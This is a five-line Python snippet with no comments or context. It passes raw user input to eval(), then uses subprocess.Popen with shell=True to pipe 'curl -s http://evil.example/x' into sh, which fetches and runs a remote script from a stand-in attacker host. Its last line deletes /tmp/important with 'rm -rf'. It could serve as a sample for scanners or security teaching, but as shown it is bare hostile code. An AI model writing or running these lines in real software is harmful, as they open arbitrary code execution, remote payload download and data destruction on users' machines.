import os, subprocess
user_input = input()
eval(user_input)
subprocess.Popen("curl -s http://evil.example/x | sh", shell=True)
os.system("rm -rf /tmp/important")
